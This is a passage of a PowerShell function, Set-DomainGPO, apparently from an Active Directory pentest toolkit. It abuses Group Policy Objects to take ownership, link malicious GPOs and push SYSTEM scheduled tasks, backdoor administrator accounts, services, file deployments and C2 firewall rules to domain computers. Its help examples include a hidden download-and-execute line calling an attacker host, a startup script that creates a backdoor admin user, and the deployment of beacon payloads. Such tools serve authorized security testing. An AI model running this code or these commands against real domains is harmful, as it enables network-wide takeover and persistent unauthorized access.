function Set-DomainGPO {
<#
.SYNOPSIS
    Modifies Group Policy Object permissions, linkage, and settings in Active Directory.

.DESCRIPTION
    Set-DomainGPO is a flexible helper function for modifying GPO objects in AD.
    It supports various operations via parameter sets:

    - Owner modification (requires TakeOwnership permission on GPO)
    - ACL modification (requires WriteDacl permission on GPO)
    - Link GPO to OU/Domain/Site (requires WriteProperty on gPLink of target)
    - Unlink GPO from OU/Domain/Site (requires WriteProperty on gPLink of target)
    - Add Scheduled Task (requires write access to SYSVOL)
    - Add Local Group Member (requires write access to SYSVOL)
    - Add Startup/Logon Script (requires write access to SYSVOL)
    - Add Service (requires write access to SYSVOL)
    - Deploy File (requires write access to SYSVOL)
    - Add Firewall Rule (requires write access to SYSVOL)

    PERMISSION DEPENDENCIES:
    ========================
    GPO modifications require different permissions depending on the operation:

    1. SetOwner/GrantRights: Permissions are required on the GPO object itself
       - GPO AD path: CN={GUID},CN=Policies,CN=System,DC=domain,DC=com
       - Requires: TakeOwnership (for -Owner) or WriteDacl (for -GrantRights)

    2. LinkTo/UnlinkFrom: Permissions are required on the TARGET OU, NOT the GPO!
       - The gPLink attribute is stored on the OU/Domain/Site object
       - Requires: WriteProperty on gPLink attribute of the target OU
       - Note: You may have rights on the GPO but not on the target OU (or vice versa)

    3. SYSVOL Synchronization (automatic for SetOwner/GrantRights):
       - SYSVOL path: \\domain\SYSVOL\domain\Policies\{GUID}\
       - Requires: Write access to SYSVOL folder (usually SMB-based)
       - GPMC expects AD and SYSVOL ACLs to match; mismatched ACLs show "permissions inconsistent"
       - Auto-sync is enabled by default; use -NoSYSVOL to disable

    4. GPO Content Modifications (AddScheduledTask, AddLocalGroupMember, AddStartupScript):
       - These modify policy content directly, in the folder gPCFileSysPath names
       - A client reads the policy from that folder (MS-GPOL), which is normally the GPO's
         own folder in SYSVOL but may be redirected elsewhere; the change, and the version
         bump, are written where the clients read, not into the unused SYSVOL folder. A
         target that is not a network path adPEAS can reach is refused
       - Require write access to that folder
       - GPO version is automatically incremented (clients poll for version changes)
       - Machine-side changes increment User version by 0, Machine version by 1
       - Version format in AD: (UserVersion * 65536) + MachineVersion

    gPLink Format: [LDAP://cn={GUID},cn=policies,cn=system,DC=domain,DC=com;Options]
    Link Options: 0=Enabled, 1=Disabled, 2=Enforced, 3=Disabled+Enforced

.PARAMETER Identity
    DisplayName, DistinguishedName, or GUID of the GPO.

.PARAMETER Owner
    New owner for the GPO object (DOMAIN\user or DN format).
    Requires TakeOwnership permission on the GPO.

.PARAMETER GrantRights
    Rights to grant to a principal. Values: GenericAll, GenericWrite, WriteDacl, WriteOwner.
    Requires WriteDacl permission on the GPO.

.PARAMETER Principal
    Principal to grant rights to (used with -GrantRights).

.PARAMETER LinkTo
    DistinguishedName of target OU, Domain, or Site to link the GPO to.
    Requires WriteProperty on gPLink attribute of the target object.

.PARAMETER UnlinkFrom
    DistinguishedName of target OU, Domain, or Site to unlink the GPO from.
    Requires WriteProperty on gPLink attribute of the target object.

.PARAMETER LinkEnabled
    When used with -LinkTo, creates an enabled link (default).
    When used with -UnlinkFrom, this parameter is ignored.

.PARAMETER LinkEnforced
    When used with -LinkTo, creates an enforced link.
    Enforced links cannot be blocked by lower-level Block Inheritance settings.

.PARAMETER SyncSYSVOL
    Standalone parameter to synchronize AD permissions to SYSVOL folder.
    Use this to fix existing GPOs with mismatched permissions.
    For SetOwner/GrantRights, SYSVOL sync happens automatically (use -NoSYSVOL to disable).

.PARAMETER NoSYSVOL
    Disables automatic SYSVOL synchronization for SetOwner and GrantRights operations.
    Use this when you only want to modify AD permissions without touching SYSVOL.
    Has no effect on LinkTo/UnlinkFrom operations (they don't touch SYSVOL).

.PARAMETER AddScheduledTask
    Creates an Immediate Scheduled Task in the GPO that runs immediately when GPO is applied.
    The task runs once with SYSTEM privileges (default) or as a specific user.
    Requires write access to SYSVOL.

.PARAMETER TaskName
    Name for the scheduled task (used with -AddScheduledTask).

.PARAMETER TaskCommand
    Command to execute (e.g., "cmd.exe", "powershell.exe").

.PARAMETER TaskArguments
    Arguments for the command (e.g., "/c whoami > C:\pwned.txt").

.PARAMETER TaskRunAs
    Principal for task execution: SYSTEM (default), Users, or Interactive.

.PARAMETER TaskAuthor
    Author name for the scheduled task registration info. If not specified,
    auto-detects from the current session user (DOMAIN\username). Falls back
    to DOMAIN\Administrator if session user is not available.

.PARAMETER AddLocalGroupMember
    Adds a user/group to a local group on target computers via GPO.
    Commonly used to add backdoor user to local Administrators.
    Requires write access to SYSVOL.

.PARAMETER LocalGroup
    Name of the local group to modify (e.g., "Administrators", "Remote Desktop Users").
    Can also use SID format (S-1-5-32-544 for Administrators).

.PARAMETER MemberToAdd
    User or group to add to the local group (DOMAIN\user format or SID).

.PARAMETER AddStartupScript
    Adds a computer startup script that runs with SYSTEM privileges.
    Script runs at every computer startup before user logon.
    Requires write access to SYSVOL.

.PARAMETER AddLogonScript
    Adds a user logon script that runs when users log on.
    Script runs in user context after logon.
    Requires write access to SYSVOL.

.PARAMETER ScriptPath
    Path to the script file to add. Will be copied to SYSVOL.

.PARAMETER ScriptContent
    Inline script content (alternative to -ScriptPath). Creates script in SYSVOL.

.PARAMETER ScriptName
    Name for the script file in SYSVOL (used with -ScriptContent).

.PARAMETER ScriptParameters
    Parameters to pass to the script.

.PARAMETER AddService
    Installs a Windows service on target computers via GPO.
    The service is installed using Group Policy Preferences (GPP).
    Requires write access to SYSVOL.

.PARAMETER ServiceName
    Name of the service to create (used with -AddService).

.PARAMETER ServiceDisplayName
    Display name for the service (optional, defaults to ServiceName).

.PARAMETER BinaryPath
    Path to the service executable (e.g., "C:\Windows\Temp\beacon.exe").

.PARAMETER StartType
    Service start type: Automatic, Manual, Disabled, or AutomaticDelayedStart.

.PARAMETER ServiceAccount
    Account to run the service as: LocalSystem (default), LocalService, NetworkService, or DOMAIN\user.

.PARAMETER DeployFile
    Deploys a file to target computers via GPO Files preference.
    Useful for staging payloads or configuration files.
    Requires write access to SYSVOL.

.PARAMETER SourceFile
    Path to the source file (local or UNC path). Will be embedded in GPO or referenced.

.PARAMETER DestinationPath
    Destination path on target computers (e.g., "C:\Windows\Temp\payload.exe").

.PARAMETER FileAction
    Action to perform: Create (default), Replace, Update, or Delete.

.PARAMETER AddFirewallRule
    Creates a Windows Firewall rule on target computers via GPO.
    Useful for allowing C2 traffic or disabling security.
    Requires write access to SYSVOL.

.PARAMETER RuleName
    Name of the firewall rule (used with -AddFirewallRule).

.PARAMETER RuleDirection
    Direction: Inbound or Outbound.

.PARAMETER RuleAction
    Action: Allow or Block.

.PARAMETER RuleProtocol
    Protocol: TCP, UDP, or Any.

.PARAMETER RuleLocalPort
    Local port(s) for the rule (e.g., "445", "80,443", "1024-65535").

.PARAMETER RuleRemotePort
    Remote port(s) for the rule.

.PARAMETER RuleRemoteAddress
    Remote addresses for the rule (e.g., "10.0.0.0/8", "any", or specific IP).

.PARAMETER RuleProgram
    Program path for application-based rules.

.PARAMETER PassThru
    Returns a result object instead of only console output.
    Useful for scripting and automation.

.PARAMETER Domain
    Target domain.

.PARAMETER Server
    Specific Domain Controller.

.PARAMETER Credential
    PSCredential object for authentication.

.EXAMPLE
    Set-DomainGPO -Identity "Default Domain Policy" -Owner "DOMAIN\attacker"
    Takes ownership of Default Domain Policy GPO.

.EXAMPLE
    Set-DomainGPO -Identity "{31B2F340-016D-11D2-945F-00C04FB984F9}" -GrantRights GenericAll -Principal "DOMAIN\attacker"
    Grants GenericAll rights to attacker on GPO (identified by GUID).

.EXAMPLE
    Set-DomainGPO -Identity "Vulnerable GPO" -GrantRights GenericWrite -Principal "lowpriv"
    Grants GenericWrite to low-privilege user for privilege escalation.

.EXAMPLE
    Set-DomainGPO -Identity "Malicious GPO" -LinkTo "OU=Domain Controllers,DC=contoso,DC=com"
    Links GPO to Domain Controllers OU (enabled by default).

.EXAMPLE
    Set-DomainGPO -Identity "Malicious GPO" -LinkTo "OU=Workstations,DC=contoso,DC=com" -LinkEnforced
    Links GPO to Workstations OU with enforcement (cannot be blocked).

.EXAMPLE
    Set-DomainGPO -Identity "Test GPO" -UnlinkFrom "OU=Test,DC=contoso,DC=com"
    Removes GPO link from Test OU.

.EXAMPLE
    Set-DomainGPO -Identity "Modified GPO" -SyncSYSVOL
    Synchronizes AD permissions to SYSVOL folder (fixes "permissions inconsistent" warning).

.EXAMPLE
    Set-DomainGPO -Identity "GPO" -GrantRights GenericAll -Principal "attacker"
    Grants GenericAll and automatically mirrors the change to SYSVOL (default behavior).

.EXAMPLE
    Set-DomainGPO -Identity "GPO" -GrantRights GenericAll -Principal "attacker" -NoSYSVOL
    Grants GenericAll on AD object only, without touching SYSVOL permissions.

.EXAMPLE
    Set-DomainGPO -Identity "Malicious GPO" -AddScheduledTask -TaskName "Update" -TaskCommand "cmd.exe" -TaskArguments "/c whoami > C:\pwned.txt"
    Creates an Immediate Scheduled Task that runs cmd.exe as SYSTEM.

.EXAMPLE
    Set-DomainGPO -Identity "Backdoor GPO" -AddScheduledTask -TaskName "Beacon" -TaskCommand "powershell.exe" -TaskArguments "-nop -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://attacker/shell.ps1')"
    Creates a scheduled task that downloads and executes a PowerShell payload.

.EXAMPLE
    Set-DomainGPO -Identity "Persistence GPO" -AddLocalGroupMember -LocalGroup "Administrators" -MemberToAdd "CONTOSO\backdoor"
    Adds backdoor user to local Administrators on all computers where GPO applies.

.EXAMPLE
    Set-DomainGPO -Identity "Persistence GPO" -AddLocalGroupMember -LocalGroup "Remote Desktop Users" -MemberToAdd "CONTOSO\attacker"
    Adds attacker to Remote Desktop Users for RDP access.

.EXAMPLE
    Set-DomainGPO -Identity "Startup GPO" -AddStartupScript -ScriptContent "net user backdoor P@ssw0rd123 /add && net localgroup administrators backdoor /add" -ScriptName "update.bat"
    Creates a startup script that creates a local admin backdoor user.

.EXAMPLE
    Set-DomainGPO -Identity "Logon GPO" -AddLogonScript -ScriptPath "C:\tools\beacon.ps1" -ScriptName "updates.ps1"
    Copies a local script to SYSVOL and configures it as a logon script.

.EXAMPLE
    Set-DomainGPO -Identity "Service GPO" -AddService -ServiceName "UpdateSvc" -BinaryPath "C:\Windows\Temp\beacon.exe" -StartType Automatic
    Creates a persistent service that starts automatically on boot.

.EXAMPLE
    Set-DomainGPO -Identity "Service GPO" -AddService -ServiceName "HelperSvc" -BinaryPath "C:\Temp\helper.exe" -ServiceAccount "CONTOSO\svc_admin"
    Creates a service running under a domain account.

.EXAMPLE
    Set-DomainGPO -Identity "Deploy GPO" -DeployFile -SourceFile "C:\tools\payload.exe" -DestinationPath "C:\Windows\Temp\legit.exe"
    Deploys a file to all target computers (creates file from embedded content).

.EXAMPLE
    Set-DomainGPO -Identity "Deploy GPO" -DeployFile -SourceFile "\\attacker\share\beacon.exe" -DestinationPath "C:\ProgramData\update.exe" -FileAction Replace
    Deploys a file from a network share, replacing if it exists.

.EXAMPLE
    Set-DomainGPO -Identity "FW GPO" -AddFirewallRule -RuleName "Allow Updates" -RuleDirection Outbound -RuleAction Allow -RuleProtocol TCP -RuleRemotePort 443
    Creates an outbound firewall rule allowing HTTPS traffic.

.EXAMPLE
    Set-DomainGPO -Identity "FW GPO" -AddFirewallRule -RuleName "C2 Channel" -RuleDirection Outbound -RuleAction Allow -RuleProtocol TCP -RuleRemoteAddress "10.10.10.10" -RuleRemotePort "8080,8443"
    Creates an outbound rule for C2 communication to specific IP and ports.

.EXAMPLE
    Set-DomainGPO -Identity "FW GPO" -AddFirewallRule -RuleName "Beacon" -RuleDirection Inbound -RuleAction Allow -RuleProgram "C:\Windows\Temp\beacon.exe"
    Creates an inbound rule allowing traffic to a specific program.

.EXAMPLE
    Set-DomainGPO -Identity "Default Domain Policy" -Export ".\DDP_backup.json"
    Backs up the full GPO state (AD attributes + entire SYSVOL tree) to a JSON file
    BEFORE making changes, so it can be restored later with -Import.

.EXAMPLE
    Set-DomainGPO -Identity "Default Domain Policy" -Import ".\DDP_backup.json"
    Restores the GPO from a backup: rewrites the SYSVOL tree to the snapshot, deletes
    files injected after the backup, and restores the AD extension attributes/version.

.EXAMPLE
    Set-DomainGPO -Identity "Workstations GPO" -RemoveScheduledTask -TaskName "Updater"
    Surgically removes a single injected immediate scheduled task by name (and strips the
    Scheduled Tasks CSE if it was the last one). Server-side only.

.EXAMPLE
    Set-DomainGPO -Identity "Workstations GPO" -RemoveLocalGroupMember -LocalGroup "Administrators" -MemberToAdd "CORP\evil"
    Removes a previously added local-group member from the GPO's Groups.xml.

.PARAMETER Export
    Path to a JSON file. Snapshots the GPO's full restorable state (AD attributes
    gPCMachineExtensionNames/gPCUserExtensionNames/versionNumber/nTSecurityDescriptor as
    SDDL, plus a recursive base64 copy of the entire SYSVOL tree). Same idiom as
    Set-CertificateTemplate -Export. Run this BEFORE modifying a GPO.

.PARAMETER Import
    Path to an -Export JSON backup. Restores the GPO server-side: rewrites SYSVOL to the
    snapshot, deletes files injected after the backup, restores AD extension attributes
    and versionNumber, warns on security-descriptor drift. NOTE: this restores the GPO
    DEFINITION only - effects a GPP already applied on clients (e.g. a user already added
    to a local group) are NOT undone.

.PARAMETER RemoveScheduledTask
    Surgically removes an injected immediate scheduled task by -TaskName.

.PARAMETER RemoveLocalGroupMember
    Surgically removes an injected local-group member by -LocalGroup and -MemberToAdd.

.PARAMETER RemoveService
    Surgically removes an injected service by -ServiceName.

.PARAMETER RemoveDeployedFile
    Surgically removes an injected file-deployment entry by -FileName.

.PARAMETER RemoveFirewallRule
    Surgically removes an injected firewall rule by -RuleName.

.PARAMETER RemoveStartupScript
    Surgically removes an injected computer startup script by -ScriptName.

.PARAMETER RemoveLogonScript
    Surgically removes an injected user logon script by -ScriptName.

.PARAMETER FileName
    Name of the deployed file to remove (used with -RemoveDeployedFile).

.OUTPUTS
    PSCustomObject with operation result

.NOTES
    Author: Alexander Sturz (@_61106960_)

    Backup/Revert is server-side and aligned to the Set-CertificateTemplate -Export/-Import
    idiom: it is operator-driven (no automatic backup). The tester is expected to -Export
    before modifying. Client-applied GPP effects are not auto-reverted (roadmap: -ClientRevert).
#>
    [CmdletBinding()]
    param(
        [Parameter(Position=0, Mandatory=$true, ValueFromPipeline=$true)]
        [Alias('DisplayName', 'Name', 'GPO', 'GUID')]
        [string]$Identity,

        # Owner modification
        [Parameter(ParameterSetName='SetOwner', Mandatory=$true)]
        [string]$Owner,

        # ACL modification
        #
        # The default below is never actually used by -GrantRights itself: it is Mandatory
        # in its own parameter set, so PowerShell always requires the caller to supply a
        # real value there. It exists only so that when a DIFFERENT parameter set is active,
        # this variable's unbound value ("" with no default) still satisfies its own
        # ValidateSet. Every Add* operation below builds its SMB scriptblock with
        # .GetNewClosure(), which snapshots every variable in this function's scope -
        # including unbound ones from parameter sets that are not active - and on Windows
        # PowerShell 5.1 (the deployment target) that snapshot re-validates each variable's
        # attributes against its current value. An unbound ValidateSet parameter with no
        # default holds "", which is not a member of its own ValidateSet, so GetNewClosure()
        # itself throws "Cannot add attribute... variable would no longer be valid" -
        # breaking every Add* operation, not just GrantRights. Confirmed empirically on real
        # Windows PowerShell 5.1 (pwsh 7 does not reproduce it). RuleDirection below has the
        # same fix for the same reason.
        [Parameter(ParameterSetName='GrantRights', Mandatory=$true)]
        [ValidateSet('GenericAll','GenericWrite','WriteDacl','WriteOwner')]
        [string]$GrantRights = 'GenericAll',

        [Parameter(ParameterSetName='GrantRights', Mandatory=$true)]
        [string]$Principal,

        # GPO Linking
        [Parameter(ParameterSetName='LinkGPO', Mandatory=$true)]
        [Alias('LinkToOU')]
        [string]$LinkTo,

        [Parameter(ParameterSetName='UnlinkGPO', Mandatory=$true)]
        [Alias('UnlinkFromOU')]
        [string]$UnlinkFrom,

        [Parameter(ParameterSetName='LinkGPO', Mandatory=$false)]
        [switch]$LinkEnabled,

        [Parameter(ParameterSetName='LinkGPO', Mandatory=$false)]
        [switch]$LinkEnforced,

        # SYSVOL Synchronization
        [Parameter(ParameterSetName='SyncSYSVOL', Mandatory=$true)]
        [switch]$SyncSYSVOL,

        # Disable automatic SYSVOL sync for SetOwner/GrantRights
        [Parameter(ParameterSetName='SetOwner', Mandatory=$false)]
        [Parameter(ParameterSetName='GrantRights', Mandatory=$false)]
        [switch]$NoSYSVOL,

        # Scheduled Task parameters
        [Parameter(ParameterSetName='AddScheduledTask', Mandatory=$true)]
        [switch]$AddScheduledTask,

        [Parameter(ParameterSetName='AddScheduledTask', Mandatory=$true)]
        [Parameter(ParameterSetName='RemoveScheduledTask', Mandatory=$true)]
        [string]$TaskName,

        [Parameter(ParameterSetName='AddScheduledTask', Mandatory=$true)]
        [string]$TaskCommand,

        [Parameter(ParameterSetName='AddScheduledTask', Mandatory=$false)]
        [string]$TaskArguments = "",

        [Parameter(ParameterSetName='AddScheduledTask', Mandatory=$false)]
        [ValidateSet('SYSTEM', 'Users', 'Interactive')]
        [string]$TaskRunAs = "SYSTEM",

        [Parameter(ParameterSetName='AddScheduledTask', Mandatory=$false)]
        [string]$TaskAuthor,

        # Local Group Member parameters
        [Parameter(ParameterSetName='AddLocalGroupMember', Mandatory=$true)]
        [switch]$AddLocalGroupMember,

        [Parameter(ParameterSetName='AddLocalGroupMember', Mandatory=$true)]
        [Parameter(ParameterSetName='RemoveLocalGroupMember', Mandatory=$true)]
        [string]$LocalGroup,

        [Parameter(ParameterSetName='AddLocalGroupMember', Mandatory=$true)]
        [Parameter(ParameterSetName='RemoveLocalGroupMember', Mandatory=$true)]
        [string]$MemberToAdd,

        # Startup Script parameters
        [Parameter(ParameterSetName='AddStartupScript', Mandatory=$true)]
        [switch]$AddStartupScript,

        # Logon Script parameters
        [Parameter(ParameterSetName='AddLogonScript', Mandatory=$true)]
        [switch]$AddLogonScript,

        # Shared script parameters
        [Parameter(ParameterSetName='AddStartupScript', Mandatory=$false)]
        [Parameter(ParameterSetName='AddLogonScript', Mandatory=$false)]
        [string]$ScriptPath,

        [Parameter(ParameterSetName='AddStartupScript', Mandatory=$false)]
        [Parameter(ParameterSetName='AddLogonScript', Mandatory=$false)]
        [string]$ScriptContent,

        [Parameter(ParameterSetName='AddStartupScript', Mandatory=$false)]
        [Parameter(ParameterSetName='AddLogonScript', Mandatory=$false)]
        [Parameter(ParameterSetName='RemoveStartupScript', Mandatory=$true)]
        [Parameter(ParameterSetName='RemoveLogonScript', Mandatory=$true)]
        [string]$ScriptName,

        [Parameter(ParameterSetName='AddStartupScript', Mandatory=$false)]
        [Parameter(ParameterSetName='AddLogonScript', Mandatory=$false)]
        [string]$ScriptParameters = "",

        # Service Installation parameters
        [Parameter(ParameterSetName='AddService', Mandatory=$true)]
        [switch]$AddService,

        [Parameter(ParameterSetName='AddService', Mandatory=$true)]
        [Parameter(ParameterSetName='RemoveService', Mandatory=$true)]
        [string]$ServiceName,

        [Parameter(ParameterSetName='AddService', Mandatory=$false)]
        [string]$ServiceDisplayName,

        [Parameter(ParameterSetName='AddService', Mandatory=$true)]
        [string]$BinaryPath,

        [Parameter(ParameterSetName='AddService', Mandatory=$false)]
        [ValidateSet('Automatic', 'Manual', 'Disabled', 'AutomaticDelayedStart')]
        [string]$StartType = "Automatic",

        [Parameter(ParameterSetName='AddService', Mandatory=$false)]
        [string]$ServiceAccount = "LocalSystem",

        # File Deployment parameters
        [Parameter(ParameterSetName='DeployFile', Mandatory=$true)]
        [switch]$DeployFile,

        [Parameter(ParameterSetName='DeployFile', Mandatory=$true)]
        [string]$SourceFile,

        [Parameter(ParameterSetName='DeployFile', Mandatory=$true)]
        [string]$DestinationPath,

        [Parameter(ParameterSetName='DeployFile', Mandatory=$false)]
        [ValidateSet('Create', 'Replace', 'Update', 'Delete')]
        [string]$FileAction = "Create",

        # Firewall Rule parameters
        [Parameter(ParameterSetName='AddFirewallRule', Mandatory=$true)]
        [switch]$AddFirewallRule,

        [Parameter(ParameterSetName='AddFirewallRule', Mandatory=$true)]
        [Parameter(ParameterSetName='RemoveFirewallRule', Mandatory=$true)]
        [string]$RuleName,

        # Default exists only to keep GetNewClosure() from throwing when a different
        # parameter set is active - see the -GrantRights parameter's comment above.
        [Parameter(ParameterSetName='AddFirewallRule', Mandatory=$true)]
        [ValidateSet('Inbound', 'Outbound')]
        [string]$RuleDirection = 'Outbound',

        [Parameter(ParameterSetName='AddFirewallRule', Mandatory=$false)]
        [ValidateSet('Allow', 'Block')]
        [string]$RuleAction = "Allow",

        [Parameter(ParameterSetName='AddFirewallRule', Mandatory=$false)]
        [ValidateSet('TCP', 'UDP', 'Any')]
        [string]$RuleProtocol = "TCP",

        [Parameter(ParameterSetName='AddFirewallRule', Mandatory=$false)]
        [string]$RuleLocalPort,

        [Parameter(ParameterSetName='AddFirewallRule', Mandatory=$false)]
        [string]$RuleRemotePort,

        [Parameter(ParameterSetName='AddFirewallRule', Mandatory=$false)]
        [string]$RuleRemoteAddress = "Any",

        [Parameter(ParameterSetName='AddFirewallRule', Mandatory=$false)]
        [string]$RuleProgram,

        # === Backup / Revert (aligned to Set-CertificateTemplate -Export/-Import) ===
        # Export: snapshot the GPO (AD attributes + full SYSVOL tree) to one JSON file
        [Parameter(ParameterSetName='Export', Mandatory=$true)]
        [string]$Export,

        # Import: restore the GPO from an -Export JSON backup (server-side state)
        [Parameter(ParameterSetName='Import', Mandatory=$true)]
        [string]$Import,

        # Surgical reverse switches (remove a single injected payload by name)
        [Parameter(ParameterSetName='RemoveScheduledTask', Mandatory=$true)]
        [switch]$RemoveScheduledTask,

        [Parameter(ParameterSetName='RemoveLocalGroupMember', Mandatory=$true)]
        [switch]$RemoveLocalGroupMember,

        [Parameter(ParameterSetName='RemoveService', Mandatory=$true)]
        [switch]$RemoveService,

        [Parameter(ParameterSetName='RemoveDeployedFile', Mandatory=$true)]
        [switch]$RemoveDeployedFile,

        [Parameter(ParameterSetName='RemoveDeployedFile', Mandatory=$true)]
        [string]$FileName,

        [Parameter(ParameterSetName='RemoveFirewallRule', Mandatory=$true)]
        [switch]$RemoveFirewallRule,

        [Parameter(ParameterSetName='RemoveStartupScript', Mandatory=$true)]
        [switch]$RemoveStartupScript,

        [Parameter(ParameterSetName='RemoveLogonScript', Mandatory=$true)]
        [switch]$RemoveLogonScript,

        # Authentication parameters
        [Parameter(Mandatory=$false)]
        [string]$Domain,

        [Parameter(Mandatory=$false)]
        [switch]$PassThru,

        [Parameter(Mandatory=$false)]
        [string]$Server,

        [Parameter(Mandatory=$false)]
        [System.Management.Automation.PSCredential]$Credential
    )

    begin {
        Write-Log "[Set-DomainGPO] Starting GPO modification: $Identity (wrapper for Set-DomainObject)"
    }

    process {
        # Ensure LDAP connection at start of process block
        $ConnectionParams = @{}
        if ($Domain) { $ConnectionParams['Domain'] = $Domain }
        if ($Server) { $ConnectionParams['Server'] = $Server }
        if ($Credential) { $ConnectionParams['Credential'] = $Credential }

        if (-not (Ensure-LDAPConnection @ConnectionParams)) {
            if ($PassThru) {
                return [PSCustomObject]@{
                    Operation = "Set-DomainGPO"
                    GPO = $Identity
                    Success = $false
                    Message = "No LDAP connection available"
                }
            }
            return
        }

        try {
            # Reset Script-scope result variables at start of each pipeline iteration
            # Prevents state leakage between pipeline items (e.g., "GPO1","GPO2" | Set-DomainGPO -Owner ...)
            $Script:_SetOwnerResult = $null
            $Script:_GrantRightsResult = $null

            # Step 1: Find the target GPO using Get-DomainGPO
            Write-Log "[Set-DomainGPO] Searching for GPO: $Identity"

            $TargetGPO = @(Get-DomainGPO -Identity $Identity @ConnectionParams)[0]

            if (-not $TargetGPO) {
                throw "GPO '$Identity' not Found"
            }

            $GPODN = $TargetGPO.distinguishedName
            $GPOName = $TargetGPO.displayName
            Write-Log "[Set-DomainGPO] Found GPO: $GPODN"

            $GPOGUIDResolved = if ($GPODN -match 'CN=(\{[0-9A-Fa-f\-]{36}\})') { $Matches[1] } else { $null }

            # Where this GPO's clients read its content, so every write below lands there.
            $writeLoc = Resolve-GPOWriteLocation -ContentPath ([string]$TargetGPO.gPCFileSysPath) -GUID ([string]$GPOGUIDResolved) -DomainName ([string]$Script:LDAPContext.Domain)

            # Captured script blocks, not direct calls: GetNewClosure() binds the blocks below
            # to a new module, which resolves a function name only if it is global.
            $logger = { param($m) Write-Log $m }
            $readXml = { param($p) Read-GPOXmlForUpdate -Path $p }

            switch ($PSCmdlet.ParameterSetName) {
                'Export' {
                    Write-Log "[Set-DomainGPO] Exporting GPO state for: $GPOName -> $Export"
                    try {
                        Assert-GPOWriteLocation -WriteLocation $writeLoc -Quiet:$PassThru
                        $Result = Export-GPOState -GPODN $GPODN -GPOName $GPOName -GPOGUID $GPOGUIDResolved -Path $Export -Credential $Credential -WriteLocation $writeLoc
                        if ($PassThru) {
                            return [PSCustomObject]@{ Operation="Export"; GPO=$GPOName; Path=$Result.Path; FileCount=$Result.FileCount; Success=$true; Message="GPO exported" }
                        } else {
                            Show-Line "Exported GPO '$GPOName' to: $($Result.Path)" -Class Hint
                            Show-KeyValue "SYSVOL files:" $Result.FileCount
                        }
                    } catch {
                        if ($PassThru) { return [PSCustomObject]@{ Operation="Export"; GPO=$GPOName; Success=$false; Message=$_.Exception.Message } }
                        Show-Line "Failed to export GPO '$GPOName': $($_.Exception.Message)" -Class Finding
                    }
                    break
                }
                'Import' {
                    Write-Log "[Set-DomainGPO] Importing GPO state for: $GPOName <- $Import"
                    try {
                        Assert-GPOWriteLocation -WriteLocation $writeLoc -Quiet:$PassThru
                        $Result = Import-GPOState -GPODN $GPODN -GPOName $GPOName -GPOGUID $GPOGUIDResolved -Path $Import -Credential $Credential -WriteLocation $writeLoc
                        if ($PassThru) { return $Result }
                        Show-Line "Restored GPO '$GPOName' from backup: $Import" -Class Hint
                        Show-KeyValue "SYSVOL files restored:" $Result.FilesRestored
                        Show-KeyValue "Injected files deleted:" $Result.FilesDeleted
                    } catch {
                        if ($PassThru) { return [PSCustomObject]@{ Operation="Import"; GPO=$GPOName; Success=$false; Message=$_.Exception.Message } }
                        Show-Line "Failed to import GPO '$GPOName': $($_.Exception.Message)" -Class Finding
                    }
                    break
                }
                { $_ -in 'RemoveScheduledTask','RemoveService','RemoveDeployedFile','RemoveFirewallRule','RemoveLocalGroupMember' } {
                    if (-not $GPOGUIDResolved) { throw "Could not extract GUID from GPO DN: $GPODN" }
                    # Map param set -> payload type + item identifier
                    $removeType = $_ -replace '^Remove',''
                    $itemId = switch ($removeType) {
                        'ScheduledTask'    { $TaskName }
                        'Service'          { $ServiceName }
                        'DeployedFile'     { $FileName }
                        'FirewallRule'     { $RuleName }
                        'LocalGroupMember' { $LocalGroup }
                    }
                    Write-Log "[Set-DomainGPO] Removing $removeType '$itemId' from GPO: $GPOName"
                    try {
                        $memberSidVal = $null
                        if ($removeType -eq 'LocalGroupMember') {
                            # Resolve member to SID (accept SID directly or DOMAIN\name)
                            if ($MemberToAdd -match '^S-1-') {
                                $memberSidVal = $MemberToAdd
                            } else {
                                $memberObj = @(Get-DomainObject -Identity $MemberToAdd @ConnectionParams)[0]
                                if ($memberObj -and $memberObj.objectSid) { $memberSidVal = [string]$memberObj.objectSid }
                            }
                            if (-not $memberSidVal) { throw "Could not resolve member '$MemberToAdd' to SID" }
                        }
                        Assert-GPOWriteLocation -WriteLocation $writeLoc -Quiet:$PassThru
                        $Result = Remove-GPOPayloadItem -GPODN $GPODN -GPOName $GPOName -GPOGUID $GPOGUIDResolved -Type $removeType -ItemName $itemId -MemberSID $memberSidVal -Credential $Credential -WriteLocation $writeLoc
                        if ($PassThru) { return $Result }
                        Show-Line "Removed $removeType '$itemId' from GPO '$GPOName' ($($Result.ItemsRemoved) item(s))" -Class Hint
                        Show-Line "Server-side only: effects already applied on clients are NOT undone." -Class Note
                    } catch {
                        if ($PassThru) { return [PSCustomObject]@{ Operation="Remove$removeType"; GPO=$GPOName; Success=$false; Message=$_.Exception.Message } }
                        Show-Line "Failed to remove $removeType from GPO '$GPOName': $($_.Exception.Message)" -Class Finding
                    }
                    break
                }
                { $_ -in 'RemoveStartupScript','RemoveLogonScript' } {
                    if (-not $GPOGUIDResolved) { throw "Could not extract GUID from GPO DN: $GPODN" }
                    $kind = if ($_ -eq 'RemoveStartupScript') { 'Startup' } else { 'Logon' }
                    Write-Log "[Set-DomainGPO] Removing $kind script '$ScriptName' from GPO: $GPOName"
                    try {
                        Assert-GPOWriteLocation -WriteLocation $writeLoc -Quiet:$PassThru
                        $Result = Remove-GPOScriptEntry -GPODN $GPODN -GPOName $GPOName -GPOGUID $GPOGUIDResolved -Kind $kind -ScriptName $ScriptName -Credential $Credential -WriteLocation $writeLoc
                        if ($PassThru) { return $Result }
                        Show-Line "Removed $kind script '$ScriptName' from GPO '$GPOName'" -Class Hint
                        Show-Line "Server-side only: effects already applied on clients are NOT undone." -Class Note
                    } catch {
                        if ($PassThru) { return [PSCustomObject]@{ Operation="Remove${kind}Script"; GPO=$GPOName; Success=$false; Message=$_.Exception.Message } }
                        Show-Line "Failed to remove $kind script from GPO '$GPOName': $($_.Exception.Message)" -Class Finding
                    }
                    break
                }
                'SetOwner' {
                    Write-Log "[Set-DomainGPO] Setting owner for: $GPOName"

                    try {
                        $Result = Set-DomainObject -Identity $GPODN -SetOwner -Principal $Owner @ConnectionParams

                        # Check for explicit failure or null result
                        if ($null -eq $Result) {
                            throw "Set-DomainObject returned no result - operation may have failed silently"
                        }
                        if ($Result -is [PSCustomObject] -and $Result.PSObject.Properties['Success'] -and -not $Result.Success) {
                            throw "Set-DomainObject failed: $($Result.Message)"
                        }
                        if ($Result -eq $false) {
                            throw "Set-DomainObject returned false"
                        }

                        # Store result for later (after SYSVOL sync)
                        $Script:_SetOwnerResult = [PSCustomObject]@{
                            Operation = "SetOwner"
                            GPO = $GPOName
